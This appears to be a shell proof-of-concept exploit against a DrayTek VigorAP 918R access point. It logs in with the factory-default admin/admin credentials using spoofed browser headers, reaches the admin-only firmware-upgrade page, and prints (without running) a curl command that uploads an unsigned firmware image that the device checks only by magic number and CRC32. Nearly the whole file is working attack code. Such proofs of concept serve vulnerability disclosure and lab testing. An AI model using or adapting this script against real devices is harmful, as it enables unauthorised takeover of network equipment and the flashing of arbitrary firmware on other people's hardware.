#!/bin/sh
# PoC — DrayTek VigorAP 918R v1.4.9 (firmware ID B12-09)
#
# The factory-default credentials admin/admin authenticate against the vendor web server (/bin/goahead,
# POST /goform/wlogin) and the resulting session opens the admin-only firmware-upgrade page, whose
# handler (/cgi-bin/upload.cgi) checks only the uImage magic + CRC32 before writing the flash.
#
# Run this only against a device/VM you own (lab device or QEMU emulation). Nothing is uploaded here:
# the last step is printed, not executed.
#
# usage: poc.sh [host] [port]        (factory default: 192.168.1.2 80)
HOST=${1:-192.168.1.2}
PORT=${2:-80}
B="http://$HOST:$PORT"
JAR=$(mktemp)
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
# goahead only accepts the form when the request looks like the one produced by the login page's
# JavaScript (a bare request without Referer/Origin is answered with 302 /autherror2.asp).
HDR="-H User-Agent:$UA -H Content-Type:application/x-www-form-urlencoded;charset=utf-8 -H Referer:$B/login.asp -H Origin:$B -H X-Requested-With:XMLHttpRequest -H Accept:application/json,text/plain,*/*"

echo "[1] unauthenticated GET /adm/upload_firmware.asp (expect 302 -> /login.asp)"
curl -s -o /dev/null -w '    -> HTTP %{http_code}  %{redirect_url}\n' --max-time 30 "$B/adm/upload_firmware.asp"

echo "[2] POST /goform/wlogin with the factory default admin/admin"
curl -s -o /dev/null -D - --max-time 30 -c "$JAR" $HDR -X POST \
     --data 'sUserName=admin&sSysPass=admin&isPC=1' "$B/goform/wlogin" | grep -iE '^HTTP|^set-cookie'
test -s "$JAR" || echo "    -> no session cookie issued"

echo "[3] GET /adm/upload_firmware.asp with that session (admin-only 'Firmware Upgrade' page)"
curl -s -b "$JAR" -A "$UA" --max-time 30 "$B/adm/upload_firmware.asp" \
     | grep -oE '<title>[^<]*</title>|action="/cgi-bin/upload.cgi"|name="filename"[^>]*'

echo "[4] control: wrong password, fresh session (expect an empty SESSION_ID_VIGOR cookie)"
curl -s -o /dev/null -D - --max-time 30 $HDR -X POST \
     --data 'sUserName=admin&sSysPass=NotTheDefault-123&isPC=1' "$B/goform/wlogin" | grep -iE '^HTTP|^set-cookie'

echo "[5] NOT EXECUTED: unsigned image accepted by upload.cgi (magic + CRC32 only), then flashed"
echo "    curl -b $JAR -F filename=@custom.all $B/cgi-bin/upload.cgi"
rm -f "$JAR"
